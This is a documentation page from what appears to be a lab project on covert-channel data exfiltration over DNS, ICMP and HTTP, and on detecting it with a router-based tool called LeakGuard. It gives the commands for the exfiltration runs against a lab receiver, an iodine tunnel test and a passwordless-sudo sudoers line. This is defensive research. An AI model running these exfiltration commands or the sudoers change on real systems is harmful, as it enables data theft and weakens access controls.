# 6. Running the experiments

Previous: [LeakGuard on the router](05-router-leakguard.md) | [Main page](../README.md) | Next: [Results](07-results.md)

Everything here has already been done once. Use this page to repeat it or to show someone how it was done.

## Before you repeat anything

The scripts can destroy or mix up the existing results:

| Script | What it does to old files |
|---|---|
| `run_all.sh`, `run_stealth.sh` | **Overwrite** the recordings in `pcaps/` |
| `exfil.py` | **Adds** a line to `results/runs.csv`, so old and new runs are averaged together |
| `run_router_lab.py`, `run_router_extra.py` | **Add** lines to the CSV files in `results/router/` |
| `analyze_all.sh` | **Overwrites** `results/`, and then copies `results/` and `pcaps/` over the ones in the shared folder |

So first copy `D:\kalishare\covert-lab\results` and `D:\kalishare\covert-lab\pcaps` to a safe place.

## Which address to use

| You are working with | Insider address |
|---|---|
| The existing recordings | 192.168.160.130 |
| New recordings in the router layout | 10.10.10.10 |

With the wrong address the detectors find no events and call every run "clean".

## Part 1: record and compare

All commands run in `~/covert-lab`.

| Step | Where | Command | Time |
|---|---|---|---|
| 1 | Receiver | `sudo python3 receiver.py` (leave it running) | |
| 2 | Insider | `sudo bash run_all.sh 192.168.160.131 eth0` | about 20 min |
| 3 | Insider | `sudo bash run_stealth.sh 192.168.160.131 eth0` | about 9 min |
| 4 | Insider | Repeat the fast runs (below) | seconds |
| 5 | Insider | Record real browsing (below) | 10 min or more |
| 6 | Insider | `sudo bash analyze_all.sh 192.168.160.130 192.168.160.131` | a few minutes |

**Step 2** records normal traffic first, then DNS, ping and web, each fast and slow: 7 recordings.

**Step 4** gives the fast runs three measurements each. These runs are not recorded.

```bash
for i in 2 3; do for ch in dns icmp http; do
  sudo python3 exfil.py --channel $ch --profile fast --receiver 192.168.160.131 --run $ch-fast-r$i
done; done
```

**Step 5** records a person browsing normally. Stop it with Ctrl+C. Ours is 21.5 minutes long.

```bash
sudo tcpdump -i eth0 -w pcaps/normal-real.pcap 'udp port 53 or icmp or tcp port 80'
```

**Step 6** runs all of these in order:

```bash
sudo python3 replay.py --home 192.168.160.130 --receiver 192.168.160.131            # Suricata
python3 detector.py --home 192.168.160.130 pcaps/*.pcap --out results/v1             # detector v1
python3 detector.py --home 192.168.160.130 --dns-burst pcaps/*.pcap --out results/v2 # detector v2
python3 sensitivity.py --home 192.168.160.130                                        # other limits
python3 ai_detector.py --home 192.168.160.130                                        # detector v3
python3 make_results.py                                                              # tables and figures
```

### Check that it worked

- On the receiver, `cat received/log.csv` shows 0 missing chunks for every run.
- The hash there is the same as `sha256sum secret.csv` on the insider.
- `analyze_all.sh` ends with "backed up results/ and pcaps/".

## Part 2: through the router

Start the router, then the insider, then the receiver. On the receiver start `sudo python3 receiver.py`.

### Prepare the model and check it

On the insider:

```bash
python3 export_model.py --home 192.168.160.130        # writes model.json
python3 test_router_guard.py --home 192.168.160.130   # must end with PASS
python3 test_blind_spots.py                           # must end with PASS
```

`export_model.py` also needs the recording of normal web addresses, `pcaps/web/learn.pcap`. To make a new one (about 2 minutes, needs internet),
start the recording in one terminal:

```bash
dumpcap -q -i eth0 -f "tcp dst port 80" -w /tmp/learn.pcapng
```

Then run `bash normal_web.sh learn` in a second one. When it is done, stop the recording with Ctrl+C and change the format:

```bash
tcpdump -r /tmp/learn.pcapng -w pcaps/web/learn.pcap
```

Copy `router_guard.py` and `model.json` to `/root/leakguard/` on the router
([how](02-lab-setup.md#step-3-the-router)).

For the large file, on the insider:

```bash
python3 make_secret.py --rows 15000 --out secret-1mb.csv
```

### The attack runs

These run on the **Windows PC**, in `D:\kalishare\covert-lab`. For each run the script starts a fresh LeakGuard, runs the theft
on the insider, stops LeakGuard and saves the numbers. The addresses and user names are at the top of `run_router_lab.py`.

```powershell
python run_router_lab.py --key C:/Users/Pugpugi/.ssh/kali_lab --repeat 5 dns:fast icmp:fast http:fast
```

```powershell
python run_router_lab.py --key C:/Users/Pugpugi/.ssh/kali_lab --repeat 3 --file secret-1mb.csv dns:fast icmp:fast http:fast
```

```powershell
python run_router_lab.py --key C:/Users/Pugpugi/.ssh/kali_lab http:slow icmp:slow dns:slow dns:fast:10 dns:slow:10 dns:stealth
```

These 30 runs together take about 20 minutes. A run is written as `channel:setting`, or `channel:setting:domains`.

The other hiding places in a web request are written as `http:setting:carrier`:

```powershell
python run_router_lab.py --key C:/Users/Pugpugi/.ssh/kali_lab --repeat 5 http:fast:address http:fast:header http:fast:form http:fast:upload
```

```powershell
python run_router_lab.py --key C:/Users/Pugpugi/.ssh/kali_lab --repeat 3 --file secret-1mb.csv http:fast:address http:fast:header http:fast:form http:fast:upload
```

```powershell
python run_router_lab.py --key C:/Users/Pugpugi/.ssh/kali_lab http:slow:address http:slow:header http:slow:form
```

The other hiding places in a DNS question:

```powershell
python run_router_lab.py --key C:/Users/Pugpugi/.ssh/kali_lab --repeat 5 dns:fast:bytes dns:fast:behind
```

```powershell
python run_router_lab.py --key C:/Users/Pugpugi/.ssh/kali_lab --repeat 3 --file secret-1mb.csv dns:fast:bytes dns:fast:behind
```

```powershell
python run_router_lab.py --key C:/Users/Pugpugi/.ssh/kali_lab dns:slow:bytes dns:slow:behind
```

The web and DNS runs with a hiding place need the `receiver.py` of 26 December or later. If the receiver was started before that, stop it with
Ctrl+C and start it again. In our own test the old receiver kept running. A second one listened on other ports (8080 for web, 5300 for DNS), and
a temporary rule on the router sent the insider's traffic there.

### Normal traffic and ping

A good result is **0 alerts**.

```powershell
python run_router_extra.py --key C:/Users/Pugpugi/.ssh/kali_lab normal
```

```powershell
python run_router_extra.py --key C:/Users/Pugpugi/.ssh/kali_lab ping
```

```powershell
python run_router_extra.py --key C:/Users/Pugpugi/.ssh/kali_lab web
```

The first takes about 2 minutes and opens 30 public websites, so the lab needs internet. The second takes 8 minutes. The third takes 1 to 2
minutes: it downloads 400 small software packages and opens websites that have no HTTPS.

### iodine

```powershell
python run_router_extra.py --key C:/Users/Pugpugi/.ssh/kali_lab iodine
```

This test uses `sudo` over SSH, where no password can be typed. It works only while both Kali machines allow `sudo` without a
password. We allowed that for the test and removed it right after:

```bash
echo "$USER ALL=(ALL) NOPASSWD: ALL" | sudo tee /etc/sudoers.d/lab    # before the test
sudo rm /etc/sudoers.d/lab                                            # after the test
```

While the first line is active, any program running as that user can take over the machine. Do this only on lab machines.

### Table and figures

```powershell
python make_router_results.py
```

It needs Matplotlib. Afterwards, `results/router/router_table.csv` and the figures `fig_router_leak`, `fig_router_web` and `fig_router_dns` in `results/figures/` are up to date.

### What LeakGuard catches and what it cannot see

```powershell
python test_blind_spots.py
```

This sends nothing over the network. The result is in [Limitations](08-limitations.md#what-gets-past-leakguard).

## A single theft by hand

1. Router: `cd /root/leakguard`, then `python3 router_guard.py --iface br-lan --lan 10.10.10.0/24 --block`
2. Insider: `python3 router_attack.py --channel dns --profile fast --file secret-1mb.csv --receiver 192.168.160.131 --results /tmp/try.csv`
3. The router prints `ALERT ... BLOCKED`. After about 6 seconds the insider prints how much got out.
4. Router: Ctrl+C, then `nft delete table inet leakguard` to unblock the insider.
